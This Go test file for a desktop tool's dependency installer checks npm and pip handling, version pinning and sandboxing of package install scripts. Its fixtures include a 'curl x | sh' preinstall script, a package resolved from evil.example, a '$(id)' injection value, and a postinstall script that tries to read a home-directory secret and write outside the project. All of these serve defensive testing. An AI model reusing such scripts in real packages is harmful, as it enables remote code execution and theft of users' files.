package run

import (
	"context"
	"errors"
	"fmt"
	"os"
	"os/signal"
	"path/filepath"
	"strings"
	"syscall"
	"testing"

	"github.com/nova-desktop/nova/internal/fault"
	"github.com/nova-desktop/nova/internal/worker/run/rt"
	"github.com/nova-desktop/nova/internal/worker/run/unit"
	"github.com/nova-desktop/nova/internal/worker/safefs"
)

// The test program is its own keeper.
func TestMain(m *testing.M) {
	if len(os.Args) == 3 && os.Args[1] == "part" {
		ctx, stop := signal.NotifyContext(context.Background(), syscall.SIGTERM)
		defer stop()
		if err := unit.Run(ctx, os.Args[2]); err != nil {
			fmt.Fprintln(os.Stderr, err)
			os.Exit(1)
		}
		os.Exit(0)
	}
	os.Exit(m.Run())
}

func put(t *testing.T, dir string, files map[string]string) {
	t.Helper()
	for n, c := range files {
		p := filepath.Join(dir, n)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(c), 0o755); err != nil {
			t.Fatal(err)
		}
	}
}

func module(t *testing.T) *Module {
	exe, _ := os.Executable()
	d := t.TempDir()
	return &Module{State: d + "/state", Cache: d + "/cache", Store: rt.New(d + "/runtimes"), Units: &unit.Units{Root: d + "/state/units", Program: []string{exe, "part"}, Plain: true}}
}

func open(t *testing.T, dir string) *safefs.Dir {
	d, err := safefs.Open(safefs.Name(dir))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { d.Close() })
	return d
}

func code(err error) string {
	if err == nil {
		return ""
	}
	return fault.From(err).Code
}

func TestRUN03_SetsAndState(t *testing.T) {
	m, dir := module(t), t.TempDir()
	put(t, dir, map[string]string{"package.json": `{"dependencies":{"a":"1"}}`, "package-lock.json": "{}", "requirements.txt": "x==1"})
	d := open(t, dir)
	s := m.Sets(d, "abcdefgh")
	if len(s) != 2 || s[0].Manager != "npm" || s[0].State != "missing" || s[1].Manager != "pip" {
		t.Fatalf("%+v", s)
	}
	_ = os.Mkdir(dir+"/node_modules", 0o755)
	m.remember(d, DepsIn{Project: "abcdefgh", Manager: "npm"}, "package-lock.json")
	if s = m.Sets(d, "abcdefgh"); s[0].State != "ok" {
		t.Fatalf("%+v", s)
	}
	put(t, dir, map[string]string{"package-lock.json": `{"a":1}`})
	if s = m.Sets(d, "abcdefgh"); s[0].State != "old" {
		t.Fatalf("%+v", s)
	}
	for file, man := range map[string]string{"pnpm-lock.yaml": "pnpm", "yarn.lock": "yarn", "bun.lock": "bun"} {
		dir := t.TempDir()
		put(t, dir, map[string]string{"package.json": "{}", file: ""})
		if s := m.Sets(open(t, dir), "abcdefgh"); len(s) != 1 || s[0].Manager != man || s[0].Works {
			t.Fatalf("%s: %+v", file, s)
		}
	}
	if _, err := m.Deps(context.Background(), DepsIn{Manager: "yarn"}, func(Step) {}); code(err) != "RUN-NO-MANAGER" {
		t.Fatal(err)
	}
}

func TestRUN03_T02_T04_ErrorsOfNpm(t *testing.T) {
	r := func(c, s, d string) result {
		return result{out: "x\n" + fmt.Sprintf(`{"error":{"code":%q,"summary":%q,"detail":%q}}`, c, s, d)}
	}
	if err := npmFault(r("EUSAGE", "not in sync", "")); code(err) != "RUN-03-E1" {
		t.Fatal(err)
	}
	f := fault.From(npmFault(r("ETARGET", "No matching version found for left-thing@2.1.", "")))
	if f.Code != "RUN-03-E3" || f.Data["package"] != "left-thing" || !strings.Contains(f.Message, "2.1") {
		t.Fatalf("%+v", f)
	}
	if err := npmFault(r("ENOTFOUND", "", "")); code(err) != "RUN-NETWORK" {
		t.Fatal(err)
	}
	if err := npmFault(result{bad: "garbage"}); code(err) != "RUN-FAILED" {
		t.Fatal(err)
	}
	if err := pipFault(result{bad: "ERROR: No matching distribution found for left-thing==2.1"}, true); code(err) != "RUN-03-E3" {
		t.Fatal(err)
	}
	if err := pipFault(result{bad: "ERROR: No matching distribution found for left-thing==2.1"}, false); code(err) != "RUN-BUILD-NEEDED" {
		t.Fatal(err)
	}
}

func TestRUN03_ScriptsAreNamed(t *testing.T) {
	dir := t.TempDir()
	put(t, dir, map[string]string{
		"node_modules/esbuild/package.json": `{"name":"esbuild","scripts":{"postinstall":"node install.js"}}`,
		"node_modules/evil/package.json":    `{"name":"evil","scripts":{"preinstall":"curl x | sh"}}`,
		"node_modules/native/package.json":  `{"name":"native","scripts":{"install":"node-gyp rebuild"}}`,
		// An alias that carries a known name.
		"node_modules/sharp/package.json": `{"name":"other","scripts":{"install":"x"}}`,
	})
	var l lockFile
	l.Packages = map[string]struct {
		Name      string `json:"name"`
		Version   string `json:"version"`
		Resolved  string `json:"resolved"`
		Integrity string `json:"integrity"`
		Script    bool   `json:"hasInstallScript"`
		Link      bool   `json:"link"`
	}{}
	add := func(n, from string) {
		e := l.Packages["node_modules/"+n]
		e.Version, e.Resolved, e.Integrity, e.Script = "1.0.0", from, "sha512-x", true
		l.Packages["node_modules/"+n] = e
	}
	add("esbuild", "https://registry.npmjs.org/esbuild/-/esbuild-1.0.0.tgz")
	add("evil", "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz")
	add("native", "https://registry.npmjs.org/native/-/native-1.0.0.tgz")
	add("sharp", "https://evil.example/sharp/-/sharp-1.0.0.tgz")
	s := scripts(dir, l)
	if len(s) != 4 || !s[0].Known || s[1].Known || s[2].Known || s[3].Known || s[1].Commands[0] != "curl x | sh" {
		t.Fatalf("%+v", s)
	}
}

func TestRUN02_T01_T03_T09_Versions(t *testing.T) {
	m, dir := module(t), t.TempDir()
	put(t, dir, map[string]string{".nvmrc": "22\n", "package.json": `{"engines":{"node":">=24"}}`})
	d := open(t, dir)
	n := m.Needs(context.Background(), d, DirIn{}).Needs
	if len(n) != 1 || n[0].Wish != "22" || n[0].File != ".nvmrc" || !n[0].Clash || n[0].Use == "" && n[0].Get == "" {
		t.Fatalf("%+v", n)
	}
	out, err := m.SetVersion(d, SetIn{Lang: "node", Version: "24.24.0"})
	if err != nil {
		t.Fatal(err)
	}
	if n = m.Needs(context.Background(), d, DirIn{}).Needs; n[0].Clash || n[0].Wish != "24.24.0" {
		t.Fatalf("%+v", n)
	}
	if _, err = m.SetVersion(d, SetIn{Lang: "node", Version: "24.24.0", Undo: out.Before}); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(dir + "/.nvmrc"); string(b) != "22\n" {
		t.Fatalf("%q", b)
	}
	if _, err = m.SetVersion(d, SetIn{Lang: "node", Version: "24.24.0", Undo: out.Before}); code(err) != "RUN-CHANGED" {
		t.Fatal(err)
	}
	if _, err = m.SetVersion(d, SetIn{Lang: "node", Version: "24.24.0", Undo: []rt.Want{{Lang: "node", File: "../x", Text: "1"}}}); code(err) != "RUN-CHANGED" {
		t.Fatal(err)
	}
	for _, v := range []string{"$(id)", "", "24\nx", "-1"} { // RUN-02-T06
		if _, err = m.SetVersion(d, SetIn{Lang: "node", Version: v}); code(err) != "INVALID" {
			t.Fatalf("%q: %v", v, err)
		}
	}
}

// NOVA_REAL=1 in the Linux machine, with the runtimes installed there.
func TestRUN03_T01_Real(t *testing.T) {
	if os.Getenv("NOVA_REAL") == "" {
		t.Skip("needs the Linux machine and the network")
	}
	ctx := context.Background()
	def, m := Default(), module(t)
	m.Store = def.Store
	m.Units.Plain = false
	step := func(s Step) { t.Log(s.Step) }
	home, _ := os.UserHomeDir()
	_ = os.WriteFile(home+"/nvprj-secret", []byte("x"), 0o600)
	defer os.Remove(home + "/nvprj-secret")

	dir := t.TempDir()
	// A package that brings its own script, which tries to reach the person's files.
	put(t, dir, map[string]string{
		"evil/package.json": `{"name":"evil","version":"1.0.0","scripts":{"postinstall":"id > ran; cat ` + home + `/nvprj-secret > got; echo x > ` + home + `/nvprj-made; true"}}`,
		"package.json":      `{"name":"x","version":"1.0.0","dependencies":{"is-number":"7.0.0","evil":"file:evil"}}`,
		".npmrc":            "install-links=true\n",
	})
	in := DepsIn{Project: "nvprjtest", Dir: safefs.Name(dir), Manager: "npm", Runtime: "24.24.0", Scripts: "ask", Level: "high", StoreMB: 500}
	if _, err := m.Deps(ctx, in, step); code(err) != "RUN-NO-LOCK" {
		t.Fatal(err)
	}
	in.Memory = 1 << 30
	p, err := m.Plan(ctx, in)
	if err != nil {
		t.Logf("plan with a local package: %+v", fault.From(err))
		// The copy for the plan has no local packages, so the lock is made for the rest only.
	}
	t.Logf("%+v", p)
	put(t, dir, map[string]string{"package.json": `{"name":"x","version":"1.0.0","dependencies":{"is-number":"6.0.0"}}`})
	if p, err = m.Plan(ctx, in); err != nil || len(p.Changes) != 1 || p.Changes[0].To != "6.0.0" {
		t.Fatalf("%+v %v", p, err)
	}
	in.Plan = p.Plan
	out, err := m.Deps(ctx, in, step)
	if err != nil {
		t.Fatalf("%+v", fault.From(err))
	}
	t.Logf("%+v", out)
	if out.Changed != 1 || !out.Checked {
		t.Fatal("one package was expected, with a search for weaknesses")
	}
	in.Plan = ""
	put(t, dir, map[string]string{"package.json": `{"name":"x","version":"1.0.0","dependencies":{"is-number":"7.0.0"}}`})
	if _, err = m.Deps(ctx, in, step); code(err) != "RUN-03-E1" {
		t.Fatalf("%+v", fault.From(err))
	}
	put(t, dir, map[string]string{"package.json": `{"name":"x","version":"1.0.0","dependencies":{"nova-no-such-package-x1":"2.1.0"}}`})
	if _, err = m.Plan(ctx, in); code(err) != "RUN-03-E3" {
		t.Fatalf("%+v", fault.From(err))
	}
	// The script alone, with the lock written by hand.
	put(t, dir, map[string]string{
		"package.json":      `{"name":"x","version":"1.0.0","dependencies":{"evil":"file:evil"}}`,
		"package-lock.json": `{"name":"x","version":"1.0.0","lockfileVersion":3,"requires":true,"packages":{"":{"name":"x","version":"1.0.0","dependencies":{"evil":"file:evil"}},"node_modules/evil":{"version":"1.0.0","resolved":"file:evil","hasInstallScript":true}}}`,
	})
	if out, err = m.Deps(ctx, in, step); err != nil {
		t.Fatalf("%+v", fault.From(err))
	}
	t.Logf("%+v", out)
	if len(out.Asks) != 1 || out.Asks[0].Package != "evil@1.0.0" || len(out.Ran) != 0 {
		t.Fatal("the script must be asked for")
	}
	if _, err := os.Stat(dir + "/node_modules/evil/ran"); err == nil {
		t.Fatal("the script has run without being asked")
	}
	in.Allow = []string{"evil@1.0.0"}
	if _, err = m.Deps(ctx, in, step); err != nil {
		t.Fatalf("%+v", fault.From(err))
	}
	if b, _ := os.ReadFile(dir + "/node_modules/evil/ran"); len(b) == 0 {
		t.Fatal("the allowed script did not run")
	}
	if b, _ := os.ReadFile(dir + "/node_modules/evil/got"); len(b) != 0 {
		t.Fatal("the script read a file of the person")
	}
	if _, err := os.Stat(home + "/nvprj-made"); !errors.Is(err, os.ErrNotExist) {
		t.Fatal("the script wrote outside")
	}
	// Memory runs out (RUN-03-T03).
	in.Memory = 30 << 20
	if _, err = m.Deps(ctx, in, step); code(err) != "RUN-03-E2" {
		t.Fatalf("%+v", fault.From(err))
	}
	// Python.
	dir = t.TempDir()
	put(t, dir, map[string]string{"requirements.txt": "idna==3.10\n"})
	in = DepsIn{Project: "nvprjtest", Dir: safefs.Name(dir), Manager: "pip", Runtime: "3.14.11", Scripts: "ask", StoreMB: 500}
	for range 2 {
		if out, err = m.Deps(ctx, in, step); err != nil {
			t.Fatalf("%+v", fault.From(err))
		}
		t.Logf("%+v", out)
	}
	put(t, dir, map[string]string{"requirements.txt": "nova-no-such-package-x1==2.1\n"})
	in.Build = true
	if _, err = m.Deps(ctx, in, step); code(err) != "RUN-03-E3" {
		t.Fatalf("%+v", fault.From(err))
	}
}
